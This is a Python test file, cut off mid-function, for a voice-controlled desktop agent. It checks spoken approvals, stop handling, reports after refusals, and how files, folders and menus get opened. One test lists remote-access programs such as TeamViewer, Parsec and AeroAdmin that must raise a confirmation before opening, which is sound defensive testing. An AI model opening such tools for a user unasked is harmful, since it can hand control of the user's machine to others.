"""The call's own rules, checked without a call: who may start a job, what counts as a yes, what stop does."""
import pathlib, sys; sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))
from here import LAB, ROOT, SCRATCH
import queue, sys, threading, time
from pathlib import Path
from types import SimpleNamespace as Fake
sys.path.insert(0, ROOT)
from app import Session
from host import Host
from speech import LocalVoice
from voice import Voice
import words


class Rolling:
    on = False
    def stop(self): was, self.on = self.on, False; return was
def fresh(voice=Voice):
    s = Session.__new__(Session)
    s.pushed, s.told = [], []
    s.push = lambda **m: s.pushed.append(m)
    # Session.tell's delayed check uses the voice's delivery guarantee.
    s.voice = Fake(say=s.told.append, know=lambda t: None, kind=voice.kind, sure=voice.sure)
    s.terppilot = Fake(coming=lambda: None, halted=False, sent=0, brain=Fake(long=10 ** 9, drop=lambda: False, slow=False), clear=threading.Event(), roll=Rolling())
    s.jobs, s.pending, s.answered, s.active, s.state, s.epoch = queue.Queue(), None, 0.0, None, "live", 1
    s.ears = Fake(talking=False, since=0.0, level=.08, feed=lambda data: None); s.lane = threading.RLock(); s.outcome, s.asked, s.log = None, (0.0, 0.0), lambda *a, **k: None
    s.host, s.asking = Fake(stop=lambda: None, busy=lambda: False, heard=lambda t: None, noted=lambda g, r: None, shown=0, doing=lambda t: False, awaits=lambda t: False, addons={}, around=lambda: ''), threading.Lock()
    s.quiet, s.moved, s.file, s.last, s.tell_front, s.head = None, 0, None, None, lambda: None, None; s.alone = False
    s.refresh = lambda: None                # the real one starts Claude Code and asks it something
    s.forget()
    return s

def hear(s, text): part(s, text); s.on_voice("heard", dict(text=text, final=True))
def says(s, text): s.on_voice("said", dict(text=text, final=True))
def hand(s, text): s.on_voice("handoff", dict(id="x", text=text, talk=[], at=time.perf_counter()))
def asked(s):
    out = []; t = threading.Thread(target=lambda: out.append(s.approve("Delete order", ["Standing mat"])), daemon=True); t.start()
    while not s.pending: time.sleep(.001)
    return t, out

def once():
    s = fresh(); hear(s, "Add an order for Ada"); [hand(s, "Add an order for Ada") for _ in range(3)]; return s.jobs.qsize() == 1
def twice_if_said_twice():
    s = fresh(); [(hear(s, "Add a lamp"), hand(s, "Add a lamp")) for _ in range(2)]; return s.jobs.qsize() == 2
def nothing_said():
    s = fresh(); hand(s, "Delete everything"); return s.jobs.qsize() == 0
def part(s, text):
    # Two listeners. The PC hears this phrase first, the service writes the entire turn.
    if s.pending and not s.began:
        s.captured_answer(words.tail(text, len(words.clean(text)) - s.phrase), time.perf_counter())
    s.on_voice("heard", dict(text=text, final=False))
def goes_on():
    s = fresh(); part(s, "Add a lamp"); hand(s, "Add a lamp"); part(s, "Add a lamp, and make it urgent"); hand(s, "Add a lamp, and make it urgent"); s.jobs.get(); return s.jobs.get_nowait()[1] == "and make it urgent"
def late_word():
    s = fresh(); part(s, "Add an order for a"); hand(s, "Add an order for a lamp"); hear(s, "Add an order for a lamp"); hand(s, "Add an order for a lamp"); return s.jobs.qsize() == 1
def stop_in_same_breath():
    s = fresh(); part(s, "Set the arm to three"); hand(s, "Set the arm to three"); s.active = "job"; part(s, "Set the arm to three Stop."); frozen = not s.terppilot.clear.is_set(); settle(.6); return frozen and s.terppilot.halted
def stop_after_a_pause():
    s = fresh(); s.active = "job"; part(s, "Let me see"); time.sleep(.9); part(s, "Let me see stop"); settle(.6); return s.terppilot.halted
def yes_in_an_open_turn():
    s = fresh(); part(s, "Delete the mat"); hand(s, "Delete the mat"); t, out = asked(s); says(s, "Delete the standing mat order?"); part(s, "Delete the mat yes"); part(s, "Delete the mat yes do it")
    assert not out
    s.on_voice("heard", dict(text="Delete the mat yes do it", final=True))
    t.join(2); return out == [True]
def leftover_of_a_yes():
    s = fresh(); hear(s, "Delete the mat"); hand(s, "Delete the mat"); t, out = asked(s); says(s, "Delete the standing mat order?"); part(s, "Yes"); time.sleep(.8)
    assert not out
    part(s, "Yes, do it")
    s.on_voice("heard", dict(text="Yes, do it", final=True))
    hand(s, "it"); hand(s, "do it"); hand(s, "Delete the mat"); t.join(2); return out == [True] and s.jobs.qsize() == 1
def old_request_again():
    s = fresh(); [(hear(s, x), hand(s, x)) for x in ("Add an order for a lamp", "What time is it")]; hand(s, "Add an order for a lamp"); return s.jobs.qsize() == 2
def silent_voice_is_told_again():
    s = fresh(); hear(s, "Who won"); hand(s, "Who won"); s.tell("Max won."); hand(s, "Who won"); return s.told == ["Max won."] * 2 and s.jobs.qsize() == 1
def not_told_twice():
    s = fresh(); hear(s, "Who won"); hand(s, "Who won"); s.tell("Max won."); time.sleep(.25); says(s, "Max won."); hand(s, "Who won"); return s.told == ["Max won."]
def swallowed():
    """The voice is given the answer of an agent, and says nothing or something else."""
    s = fresh(); s.call, s.mode = 1, ""; s.host = Host.__new__(Host); s.host.s, s.host.push, s.host.addons, s.host.log = s, s.push, {}, s.log; a = dict(heard=False); s.host.say(NEWS, of=a); return s, a
NEWS = "Billing says: All 212 passed."
def settle(long):
    """Until everything that comes within that time has come. On a full PC what is due by then gets its turn a little later, so a few turns more."""
    time.sleep(long)
    for _ in range(10): time.sleep(.005)
def waits(what, long): end = time.time() + long; [time.sleep(.02) for _ in iter(lambda: time.time() < end and not what(), False)]; return what()
def swallowed_answer_is_told_again():
    """Five times: silence, a filler, the end of another sentence, a word of his in between, and work that has to end first. On the second try he hears it, and never a third time."""
    all_ = [swallowed() for _ in range(5)]
    says(all_[1][0], "One moment."); all_[2][0].on_voice("said", dict(text="and the lamp is on.", final=True)); all_[4][0].active = "job"; time.sleep(9); early = len(all_[4][0].told); all_[4][0].active = None
    if early != 1 or not waits(lambda: all(s.told == [NEWS] * 2 for s, _ in all_), 9): return False
    for s, _ in all_: says(s, "Your billing chat says all 212 tests passed.")
    settle(8.5); return all(s.told == [NEWS] * 2 and a["heard"] and not s.news for s, a in all_)
def heard_answer_is_not_told_again():
    (s, a), (q, b), (k, c) = (swallowed() for _ in range(3)); s.on_voice("said", dict(text="Billing is back", final=False)); q.state = "idle"
    two = waits(lambda: len(k.told) == 2, 14); settle(9); return s.told == q.told == [NEWS] and a["heard"] and not b["heard"] and two and k.told == [NEWS] * 2 and not c["heard"] and not k.news       # swallowed twice, or the call ended: the next one begins with it
def report_after_a_stop():
    """What he hears after "stop" is what is there."""
    def heard(midway, *steps):
        class Over(BaseException): pass
        s = fresh(); line = [(1, "draw it", [], None)]; s.speak, s.goals, s.wrote = s.told.append, 0, 0; s.refresh = s.rests = lambda: None
        s.jobs = Fake(get=lambda: line.pop() if line else (_ for _ in ()).throw(Over()), empty=lambda: True); s.desktop = Fake(current=lambda: None)
        s.terppilot.midway = lambda: midway; s.terppilot.run = lambda *a, **k: (setattr(s, "epoch", 2), dict(status="stopped", say="", steps=list(steps), calls=0, total_ms=9))[1]
        try: s.carry_out()
        except Over: return s.told[-1]
    nothing, part, stays, two = heard((False, False)), heard((True, True)), heard((True, False), dict(do="click")), heard((False, False), dict(do="click"), dict(do="click"))
    ok = nothing == "Stopped before I changed anything." and "before" not in part and part.endswith("Say undo that and I take it back.") and "part of it may be there" in stays and "undo" not in stays and two == "Stopped. 2 steps had already run."
    return ok or print("   ", nothing, part, stays, two)
def a_video_of_another_job_is_left_alone():
    """Another agent had started a video in place of another one. His next request, about something else, paused the first of them."""
    import deck
    class Over(BaseException): pass
    s, seen, line = fresh(), [], [(1, "add milk to my list", [], None)]; s.speak, s.goals, s.wrote = s.told.append, 0, 0; s.refresh = s.rests = lambda: None; s.desktop = Fake(current=lambda: None)
    s.jobs = Fake(get=lambda: line.pop() if line else (_ for _ in ()).throw(Over()), empty=lambda: True); s.terppilot.midway = lambda: (False, False)
    s.terppilot.run = lambda *a, **k: seen.append((list(deck.left), list(deck.over))) or dict(status="stopped", say="", steps=[], calls=0, total_ms=9)
    alone, deck.alone = deck.alone, lambda *a: None; deck.left[:], deck.over[:] = [("tab", "video")], [("window", "tab"), [("tab", "video")]]
    try: s.carry_out()
    except Over: return seen == [([], [None, []])] or print("   ", seen)
    finally: deck.alone = alone; deck.left.clear(); deck.over[:] = None, []
def yes_after():
    s = fresh(); t, out = asked(s); says(s, "Delete the standing mat?"); hear(s, "Yes, do it."); t.join(2); return out == [True]
def a_click_counts_for_its_own_card():      # the click was on its way when that question ended and another one came up
    s = fresh(); t, out = asked(s); old = s.pending["card"]["of"]; s.answer(False, "stop"); t.join(2); t, out = asked(s); s.pending["shown"] -= 60; s.clicked(True, old); time.sleep(.1)
    open_ = not out; s.clicked(True, s.pending["card"]["of"]); t.join(2); return open_ and out == [True]

def speech_noticed_while_checking_a_yes():
    s, heard = fresh(), []
    s.speakers, s.whose = Fake(others=lambda: bool(heard), theirs=lambda a, b: heard.append(True)), Fake(doubt=lambda a, b: "")
    s.pending = p = dict(what="Delete order", at=1, put=2, shown=1, done=threading.Event())
    s.settled("Yes.", 3); held = p.get("press") and not p["done"].is_set()
    s.settled("No.", 4); return held and p["done"].is_set() and not p["yes"]
def yes_before():
    s = fresh(); t, out = asked(s); hear(s, "Yes."); time.sleep(.1); open_ = not out; s.answer(False, "test"); t.join(2); return open_ and out == [False]
def yes_overlapping():
    s = fresh(); t, out = asked(s); s.on_voice("heard", dict(text="yes", final=False)); says(s, "Delete the standing mat order?"); s.on_voice("heard", dict(text="yes", final=True))
    time.sleep(.1); open_ = not out; s.answer(False, "test"); t.join(2); return open_
def yes_said_before_but_written_after():
    def one(age, text, again=False):
        s = fresh(); t, out = asked(s); p = s.pending; s.ear = age and time.perf_counter() - age
        says(s, "Delete the standing mat order?")
        s.ears.talking = again       # a new phrase began while the earlier transcript was on the way
        if age is None: s.captured_answer(text, time.perf_counter())
        s.on_voice("heard", dict(text=text, final=True))
        if again:
            if p["done"].is_set(): return False
            hear(s, "Yeah.")
        approved = p["done"].is_set()
        if not approved: s.answer(False, "test")
        t.join(2)
        return out if approved else []
    got = [one(1, "Yeah."), one(None, "Yeah."), one(8, "Yeah."), one(1, "No."), one(1, "Yeah.", True)]
    return got == [[], [True], [], [False], [True]] or print("   ", got)
def a_pause_is_not_a_final_yes():
    """Either listener may finish first. The service can replace its whole preview, even after a pause."""
    from unittest.mock import patch
    from voice import Voice
    wrong = []
    for local in ("before preview", "after pause", "after final"):
        for final in ("Yes, but not now.", "No.", "Stop.", "Yes.", "interrupted"):
            s = fresh()
            s.pending = p = dict(what="Delete order", at=1, put=2, shown=1, done=threading.Event())
            s.speakers = Fake(others=lambda: False, theirs=lambda *a: None)
            s.whose = Fake(doubt=lambda *_: "")
            s.ears.talking = True
            voice = Voice(s.on_voice)       # just the event decoder
            onset = time.perf_counter() - .01
            def pc():
                s.captured_answer("Yes.", onset)
                s.ears.talking = False
            if local == "before preview": pc()
            with patch.object(threading.Timer, "start", lambda timer: None):
                voice.realtime("transcript/delta", dict(role="user", delta="Yes"))
            timer = s.quiet
            if timer: timer.function(*timer.args, **timer.kwargs)
            if local == "after pause": pc()
            early = p["done"].is_set()
            if final == "interrupted": s.stop()
            voice.realtime("transcript/done", dict(role="user", text="Yes." if final == "interrupted" else final))
            if local == "after final":
                early |= final == "Yes." and p["done"].is_set()
                pc()
            if (early or not p["done"].is_set() or p.get("yes") != (final == "Yes.")
                    or final in ("Stop.", "interrupted") and p.get("how") != "stop"):
                wrong.append((local, final, early, p.get("yes"), p.get("how")))
    return not wrong or print("   ", wrong)

def the_whole_answer_survives_a_pause():
    """A service delta may end mid-word. The final replaces it, it isn't just the tail."""
    import app
    from unittest.mock import patch
    from voice import Voice
    wrong = []
    for first in (True, False):       # this PC finishes before the preview, or after its pause
        for prefix, final, want in (("He said", "He said yes.", None), ("I cannot say", "I cannot say yes.", None),
                                    ("Ye", "Yes.", True), ("Go", "Go ahead.", True), ("Ye", "No.", False),
                                    ("Yes", "", None)):
            s = fresh()
            s.pending = p = dict(what="Delete order", at=1, put=2, shown=1, done=threading.Event())
            s.speakers = Fake(others=lambda: False, theirs=lambda *a: None)
            s.whose = Fake(doubt=lambda *_: "")
            onset = time.perf_counter() - .5
            with patch.object(app, "Ears", lambda heard, **kw: Fake(heard=heard, since=onset, talking=True)):
                s.ears = s.new_ears(dict(voice=dict(use="chatgpt"), ears={}))
            def pc():
                s.ears.heard("Yes.", onset, onset + .4)
                s.ears.talking = False
            voice = Voice(s.on_voice)
            if first: pc()
            with patch.object(threading.Timer, "start", lambda timer: None):
                voice.realtime("transcript/delta", dict(role="user", delta=prefix))
            timer = s.quiet
            if timer: timer.function(*timer.args, **timer.kwargs)
            if not first: pc()
            early = p["done"].is_set()
            voice.realtime("transcript/done", dict(role="user", text=final))
            if not final:       # the PC's earlier yes cannot be reused by a later transcript
                early |= p["done"].is_set()
                voice.realtime("transcript/done", dict(role="user", text="Yes."))
            got = p.get("yes") if p["done"].is_set() else None
            if early or got is not want:
                wrong.append((first, prefix, final, early, got))
    return not wrong or print("   ", wrong)

def yes_and_is_not_over():
    # Wait for the rest. A second instruction can change what the yes was about.
    for want, phrases in ((None, ("Yes, and", "Yeah, so...", "Yes and, um", "Yes, and send it.", "Definitely so far.", "Do so and")),
                          (True, ("And yes.", "So, yes.", "Yes, do so.", "Yes, do it.", "Definitely.", "Yes, and do it.", "Definitely so.")), (False, ("No, and",))):
        if wrong := [t for t in phrases if words.verdict(t) is not want]:
            return print("   ", wrong)
    for ending in ("come over.", "wait."):
        s = fresh(); t, out = asked(s)
        try:
            says(s, "Delete the standing mat order?")
            part(s, "Yes, and"); settle(.9)
            if not s.pending or out: return False
            hear(s, "Yes, and tell Tom to " + ending)
            # "wait" vetoes the action. Check the result after it arrives, not whether
            # the waiting thread happened to run yet.
            if ending == "wait.":
                t.join(2)
                if out != [False]: return False
            else:
                for phrase in ("Yes, and send it.", "Definitely so far."):
                    if not s.pending or out: return False
                    hear(s, phrase)
                if not s.pending or out: return False
                hear(s, "Yes, do it.")
                t.join(2)
                if out != [True]: return False
        finally:
            s.answer(False, "test")
            t.join(2)
    return True
def yes_and_stop_ends_the_job():         # "Yeah, stop" did, and "Ja, stopp" went on as another request
    import tongue
    def one(code, text, alone):
        tongue.use(code); s = fresh(); s.active, s.alone = "job", alone; now = time.perf_counter()
        s.voice.hush, s.voice.go_on, s.ears.peak = lambda: None, lambda: None, 0.0; s.turn_here(text, now - 1, now) if alone else hear(s, text); return s.terppilot.halted
    try: wrong = [(c, t, a) for c, t in (("en", "Yeah, stop."), ("es", "Sí, para."), ("de", "Ja, stopp."), ("fr", "Oui, arrête."), ("pt", "Sim, para."), ("it", "Sì, fermati.")) for a in (False, True) if not one(c, t, a)] + [t for t in ("Si para", "Sí, para Ana") if tongue.use("es") or words.is_stop(t)]
    finally: tongue.use("en")
    return not wrong or print("   ", wrong)
def voice_cannot_say_yes():
    s = fresh(); t, out = asked(s); says(s, "Delete the standing mat order?"); says(s, "Yes, do it."); hand(s, "Yes, do it."); time.sleep(.1); open_ = not out; s.answer(False, "test"); t.join(2); return open_
def unclear():
    s = fresh(); t, out = asked(s); says(s, "Delete the standing mat order?"); hear(s, "Hmm, which one is that?"); time.sleep(.1); open_ = not out; s.answer(False, "test"); t.join(2); return open_
def no():
    s = fresh(); t, out = asked(s); says(s, "Delete the standing mat order?"); hear(s, "No, delete the lamp order instead."); hand(s, "No, delete the lamp order instead."); t.join(2); return out == [False] and s.jobs.qsize() == 1
def no_and_then_something_else():       # the local voice: what follows the no used to be lost
    def after(text):
        s = fresh(LocalVoice); s.voice.hush = s.voice.go_on = lambda: None; t, out = asked(s); s.pending["put"] = time.perf_counter() - 9
        now = time.perf_counter(); s.turn_here(text, now - 1, now); t.join(2); time.sleep(2.2); return out == [False] and [s.jobs.get()[1] for _ in range(s.jobs.qsize())]
    return (after("No, just open the folder, it's on my desktop.") == ["No, just open the folder, it's on my desktop."]
            and all(after(x) == [] for x in ("No.", "No, leave it.", "No, don't open it.", "No, never open that.")))
def the_corners_are_no_yes_to_a_building():
    import extras
    asked_, replies = [], []
    mate = extras.Extra(Fake(data=Path(SCRATCH), approve=lambda what, *a: asked_.append(what)), extras.find("mate")).real
    mate.link.tell = lambda goal, **m: replies.append((goal, m))
    for rev, h in ((1, 2), (2, 1)):
        mate.ask(dict(kind="parts", w=17, d=6, h=h, n=102 * h, rev=rev), 7)
    return len(asked_) == 2 and "204 blocks" in asked_[0] and "102 blocks" in asked_[1] and replies == [(7, dict(yes=False, rev=rev)) for rev in (1, 2)]
def a_no_ends_the_request():            # an add-on asked, he said no: the brain used to try the same again, up to three times
    import pc, json as j, pilot as L
    asked_, thought = [], []
    class Sys:
        DO, told = {"sys"}, lambda s, step: ""
        def quick(s, *a): return None
        def serve(s, step, window): asked_.append(step); raise pc.Declined("the user said no, so it was not opened")
    class Brain:
        def ask(b, prompt, feed): thought.append(prompt); feed(j.dumps(dict(do="sys", act="file")) + "\n" + j.dumps(dict(do="done", say="Opened.")) + "\n"); return {}
    one, add = L.TerpPilot(None, Brain(), lambda *a: False), Sys(); one.host = Fake(owner=lambda do: add if do == "sys" else None, quick=lambda *a: None)
    r = one.run("open the harbor folder", None, 5, Fake(describe=lambda w: "", has=lambda n: False, running=lambda n: None, elsewhere=lambda *a: None))
    return r["status"] == "declined" and len(asked_) == len(thought) == 1 and r["say"] == "Okay, it was not opened."
def a_page_in_a_usual_window_sends_with_enter():        # WhatsApp and the like: a page, but not in a browser's window. There is a document in it, and yet enter sends what stands in its message box
    from pilot import TerpPilot; import native
    real, native.kind = native.kind, lambda window_id: "WinUIDesktopWin32WindowClass"
    chat = {1: dict(role="Document", label="WhatsApp"), 2: dict(role="Group", label="", parent_index=1), 3: dict(role="Edit", label="Type a message", parent_index=2), 4: dict(role="Button", label="Send", parent_index=2)}
    editor = {1: dict(role="Document", label="Text editor"), 2: dict(role="Button", label="Settings"), 3: dict(role="Edit", label="Find")}; letter = {1: dict(role="Document", label="Letter"), 2: dict(role="Edit", label="Page 1 content", parent_index=1)}
    win = lambda rows: Fake(app="x.exe", at=dict(pid=1, window_id=5), rows=rows, options={}, text="", title="x", snapshot=1)
    T = Fake(guest=None, host=None, steps=[], warned=set(), typed=None, spoken="", his=lambda t: True); two = dict(do="type", text="Hi Sam\nsee you at 7")
    try: ask = [TerpPilot.risk(T, two, win(r)) for r in (chat, editor, letter)]; early = [TerpPilot.pours(T, two, win(r)) for r in (chat, editor)]
    finally: native.kind = real
    return (bool(ask[0]) and "send it" in ask[0], ask[1:], early) == (True, [None, None], [False, True]) or print("   ", ask, early)

def programs_that_let_others_in_are_asked_about():
    """"Open the box", and the model says that is Parsec: he hears the name first. Not when he said it himself, and not for any other app."""
    import desktop, pilot as L
    def ends(said, app):
        cards, opened = [], []
        class Desk(desktop.Desktop):
            def __init__(d): d.apps, d.front, d.seen = {app.casefold(): 1}, 1, {}
            windows = lambda d: []; titled = elsewhere = lambda d, *a: None; current = lambda d: page; describe = lambda d, w: ""; open = lambda d, name: opened.append(name) or page
        page = Fake(at=dict(window_id=1, pid=1), rows={}, text="", title="w", app="x.exe", options={}, blind=False, snapshot=1, describe=lambda: "", holds=lambda c: False); page.read = lambda: page
        brain = Fake(long=10 ** 9, name="b", short=False, slow=False, asking=False, dropped=False, drop=lambda: True, gone=lambda: False, ask=lambda text, on_text=None, picture=None: on_text(f'{{"do":"open","app":"{app}","say":"Opening it."}}\n') or dict(final="", text=""))
        L.TerpPilot(Fake(call=lambda *a, **k: dict(ok=True, data={}, image=None)), brain, lambda what, item="": cards.append(str(what)) or False).run(said, page, 5, Desk()); return cards, len(opened)
    apps = "Parsec", "LogMeIn", "GoToMyPC", "RemotePC", "Supremo", "AeroAdmin", "Ammyy Admin", "DWAgent", "DWService", "NoMachine", "Zoho Assist", "RealVNC Viewer", "TeamViewer", "Quick Assist"
    wrong = [(a, x) for a in apps if (x := ends("open the box", a)) != ([f"Open {a}"], 0)] + [(a, x) for said, a in (("open Parsec", "Parsec"), ("open the box", "Dropbox"), ("open the box", "Notepad")) if (x := ends(said, a)) != ([], 1)]
    return not wrong or print("   ", wrong)
def opens_folders_and_asks_for_programs():
    import os, tempfile, system
    asked_, opened = [], []; host = Fake(approve=lambda what, item="": asked_.append(what) and False, hands=None)
    s = system.System.__new__(system.System); s.host, s.windows, s.front = host, lambda: [], lambda h: None; real, system.until, start = system.until, lambda test, *a: True, getattr(os, "startfile", None)
    os.startfile = opened.append
    try:
        with tempfile.TemporaryDirectory() as d:
            for name in ("HARBOR", "old.app.py"): os.mkdir(os.path.join(d, name)); s.open(os.path.join(d, name))
            free = not asked_ and len(opened) == 2
            for name in ("tool.py", "tool.exe", "tool"):
                Path(d, name).write_text(""); 
                try: s.open(os.path.join(d, name))
                except system.Declined: pass
            return free and len(opened) == 2 and asked_ == ["Run tool.py", "Run tool.exe", "Run tool"]
    finally: system.until, os.startfile = real, start
def the_folder_with_that_very_name():
    import system
    f = system.Files.__new__(system.Files); now = time.time(); f.roots, f.places, f.dirty, f.lock, f.hurry, f.ready = ["C:\\path"], {}, set(), threading.RLock(), threading.Event(), {"C:\\path": threading.Event()}; f.ready["C:\\path"].set(); f.used, f.rest, f.fresh = Fake(all=dict, leads=lambda x: None), [], lambda: None
    f.dirs = {"C:\\path": [("HARBOR", "folder", 0, now - 9e6, now - 9e6), ("harbor_old", "folder", 0, now - 5, now - 5)]}
    return [p[0][8:] for p in f.find("harbor", "folder")[0]] == ["HARBOR", "harbor_old"]
def a_folder_without_being_told_so():
    """The planner left out the kind, so only files were looked through, and "there is no harbor folder". A file that only mentions it is no better, and one that is called that is."""
    import system
    def opens(files, how=""):
        def find(words_, kind, where, when, deep=False): f.how = "" if kind == "folder" else how; return ([("C:\\path\\HARBOR", 0, time.time())], 1, []) if kind == "folder" else (files, len(files), [])
        f = Fake(places={}, find=find); s, opened = system.System.__new__(system.System), []; s.files, s.open, s.host = f, opened.append, Fake(said="open harbor"); s.do_find(dict(words="harbor", open=True), None); return opened
    file = [("C:\\path\\harbor.txt", 9, time.time())]; return opens([]) == opens(file, "by what is in it") == ["C:\\path\\HARBOR"] and opens(file) == ["C:\\path\\harbor.txt"]
def open_the_picture_is_not_the_pdf():
    """It found a PDF and then a picture, and "open the picture" opened the PDF."""
    import system
    s = system.System.__new__(system.System); s.fresh, s.kept, s.addons = time.time(), dict(done=None), {}
    def which(kind, *names): s.found = ["C:\\path\\" + n for n in names]; n = s.which(kind); return n if n is None else names[n]
    return (which("picture", "a.pdf", "b.png") == "b.png" and which("photo", "a.JPG", "b.png") == "a.JPG" and which("picture", "a.pdf", "b.png", "c.png") is None and which("video", "a.pdf") is None
            and which("file", "a.pdf", "b.png") == "a.pdf" and which("folder", "a.pdf") is None and which("pdf", "b.png", "a.pdf") == "a.pdf")
def proof_in_ordinary_windows():
    """In a window without a page, "changed" never held."""
    import pilot as L
    rows = lambda *names: {i: dict(role="ListItem", label=n) for i, n in enumerate(names)}
    class Win(L.Window):
        def __init__(w, before, now): L.Window.__init__(w, None, 0, 0); w.rows, w.now = before, now
        def read(w):
            if w.now is None: raise L.Stop("cannot read the window")
            w.rows, w.text = w.now, " ".join(r["label"] for r in w.now.values()); return w
    one, before = L.TerpPilot(None, None, None), Win(rows("A", "HEALTH", "Z"), None); one.prior = {}
    left = lambda now, checks: one.shows(Win(before.rows, now), checks, before)
    return left(rows("one", "two"), [dict(changed=1)]) == [] and left(rows("new", "A", "HEALTH", "Z"), [dict(changed=1)]) == [dict(changed=1)] and left(rows("A"), [dict(changed=9)]) == [dict(changed=9)]
def closed_is_proof():
    """The X was pressed and the window was gone, and it still said "The window shows no confirmation, though"."""
    import json, native, pilot as L
    def ends(goal, closes=True, expect=()):
        up = [True]; asked = []
        class Win(L.Window):
            def __init__(w): L.Window.__init__(w, None, 1, 7); w.app, w.title = "x.exe", "Scratch Pad"
            def read(w):
                if not up[0]: raise L.Stop("cannot read the window")
                w.rows, w.text, w.snapshot = {6: dict(role="Button", label="Close")}, "Scratch Pad", "s"; return w
            def describe(w): return "A window."
        class Brain:
            long, name, slow = 10 ** 9, "b", False
            def drop(b): return True
            def ask(b, text, on_text=None, picture=None):
                asked.append(text); on_text(('{"do":"click","id":6}\n' if len(asked) == 1 else "") + json.dumps(dict(do="done", expect=list(expect), say="The window is closed.")) + "\n"); return dict(final="", text="")
        def press(*a, **k): up[0] = not closes; return dict(ok=True, ms=1, data={}, image=None, text="")
        one = L.TerpPilot(Fake(call=press), Brain(), lambda *a: True); one.touch = lambda *a, **k: None; one.risk = lambda *a: None; one.reflex = lambda *a, **k: None; one.pointed = lambda g: ""
        r = one.run(goal, Win(), 4, Fake(describe=lambda w: "", current=lambda: None), []); return r["status"], r["say"], len(asked)
    real = native.u; u = lambda up: type("U", (), dict(__getattr__=lambda s, n: getattr(real, n), IsWindow=lambda s, h: up, IsWindowVisible=lambda s, h: up))(); native.u = u(False)
    try:
        shut = ends("close this window"), ends("please close Scratch Pad", expect=[dict(gone="Milk")]), ends("save it and close the window"), ends("press the last button")
        native.u = u(True); still = ends("close this window", closes=False)
    finally: native.u = real
    return shut[0] == shut[1] == ("done", "The window is closed.", 1) and "done" not in (shut[2][0], shut[3][0], still[0])
def that_file_is_not_the_file_menu():
    import reflex
    rows = [dict(id=1, role="MenuItem", label="File", at=(0, 0, 9, 9)), dict(id=2, role="MenuItem", label="View", at=(0, 0, 9, 9))]; hit = lambda t: (reflex.find(t, Fake(), lambda: rows) or Fake(name=None)).name
    return hit("and open that file") is hit("open the folder") is None and hit("click file") == "File" and hit("open the file menu") == "File" and hit("open view") == "View"
def opening_is_not_all_of_it():
    """"Open Paint and draw me a mouse" ended as soon as Paint was up."""
    import words
    return all(map(words.more_to_do, ("open Paint and draw me a mouse", "open notepad, then type hello", "start Spotify and then play some jazz", "no wait, type meeting at noon and save it"))) and not any(map(words.more_to_do, ("open Paint", "open the drag and drop folder", "open Paint and Notepad", "No, just open the zed folder", "okay, please open Paint", "and then save it", "start Command and Conquer"))) and words.more_to_do("open Paint and then please draw me a mouse.") == "draw me a mouse"
def a_no_tells_what_was_done_already():
    """After a no to Submit it said "Nothing was sent or changed", with the name filled in already."""
    import json, pilot as L
    def ends(*steps, goal="fill in the form and submit it"):
        rows = {1: dict(role="Edit", label="Name", value=""), 3: dict(role="Edit", label="City", value=""), 5: dict(role="Edit", label="Card number", value=""), 4: dict(role="Button", label="Next"), 9: dict(role="Button", label="Submit")}
        class Win(L.Window):
            def __init__(w): L.Window.__init__(w, None, 1, 7); w.app, w.title, w.rows, w.text, w.snapshot, w.options = "x.exe", "Form", rows, "Form", "s", {}
            def read(w): return w
            def describe(w): return json.dumps(rows)
        class Brain:
            long, name, slow = 10 ** 9, "b", False
            def drop(b): return True
            def ask(b, text, on_text=None, picture=None): [on_text(json.dumps(x) + "\n") for x in (*steps, dict(do="click", id=9))]; return dict(final="", text="")
        def press(*a, element_token="", value=None, **k):
            if value is not None: rows[int(element_token[2:])]["value"] = value
            return dict(ok=True, ms=1, data={}, image=None, text="")
        one = L.TerpPilot(Fake(call=press), Brain(), lambda *a: False); one.touch = lambda *a, **k: None; one.reflex = lambda *a, **k: None; one.pointed = lambda g: ""; one.risk = lambda step, w: "Submit: x" if step.get("id") == 9 else None
        return one.run(goal, Win(), 4, Fake(describe=lambda w: "", current=lambda: None), [])["say"]
    put = lambda i, v: dict(do="set", id=i, value=v)
    none, one, two, more = ends(), ends(put(1, "Sam")), ends(put(1, "Sma"), put(1, "Sam"), put(3, "Leeds")), ends(put(1, "Sam"), dict(do="click", id=4)); card = ends(put(1, "Sam"), put(5, "4111 1111"))
    return (none == "I did not do it: Submit. Nothing was sent or changed." and one == 'I did not do it: Submit. Nothing was sent, but it still has what I filled in: Name: "Sam".'
            and "changed" not in two and 'Name: "Sam", City: "Leeds"' in two and "Sma" not in two and "Nothing was sent" not in more and 'Name: "Sam"' in more and "had done before that stays" in more
            and 'Name: "Sam", Card number' in card and "4111" not in card or print("   ", none, one, two, more, card))
def no_guessing_in_a_menu():
    """"Save it" pressed File, and then a number made up before the menu was open. That was the window's System button, and it said "saved"."""
    import pilot as L
    rows = {1: dict(role="MenuItem", label="File"), 3: dict(role="MenuItem", label="System"), 4: dict(role="Button", label="Go")}; pressed = []
    class Win(L.Window):
        def __init__(w): L.Window.__init__(w, None, 1, 1); w.rows, w.snapshot = rows, "s"
        def read(w): return w
        def describe(w): return ""
    one, win = L.TerpPilot(Fake(call=lambda *a, **k: (pressed.append(k["element_token"]), dict(ok=True, ms=1, text=""))[1]), None, lambda *a: True), Win(); one.emit = lambda *a, **k: None; one.touch = lambda *a, **k: None; one.risk = lambda *a: None; one.first = 1
    menu = {5: dict(role="MenuItem", label="Save")}; one.saw = 1, {i: (r["role"], r["label"]) for i, r in rows.items()}
    real, one.hands.call = one.hands.call, lambda *a, **k: (rows.update(menu) if k["element_token"] == "s:1" else None, real(*a, **k))[1]
    one.act(dict(do="click", id=1), win)
    try: one.act(dict(do="click", id=3), win); return False
    except L.Stop as e: named = "'File' is open" in str(e)
    one.act(dict(do="click", id=5), win); rows.pop(5); one.act(dict(do="click", id=4), win); return named and pressed == ["s:1", "s:5", "s:4"]        # what was in the menu is no guess, and once it is closed the old numbers hold again
def a_tk_menu_waits_for_his_spoken_yes():
    """The popup was read and closed. Even a harmless choice needs its own yes to reopen it."""
    from concurrent.futures import ThreadPoolExecutor
    from unittest.mock import patch
    import pilot as L, tkmenu

    def try_one(leaf, reply):
        s, presses = fresh(), []
        one = s.terppilot = L.TerpPilot(None, s.terppilot.brain, s.approve)
        s.active = one.goal = one.spoken = "Activate Grid once in Options" if leaf == "Grid" else "Choose Fast in Options"
        win = one.window = L.Window(None, 0, 7)
        win.title, win.app, one.waited = "Practice", "practice.exe", 0
        win.rows = win.painted = {3: dict(id=3, role="Button", label="Options", seen=True, box=(0, 0, 80, 26))}
        win.read = win.look = lambda: win
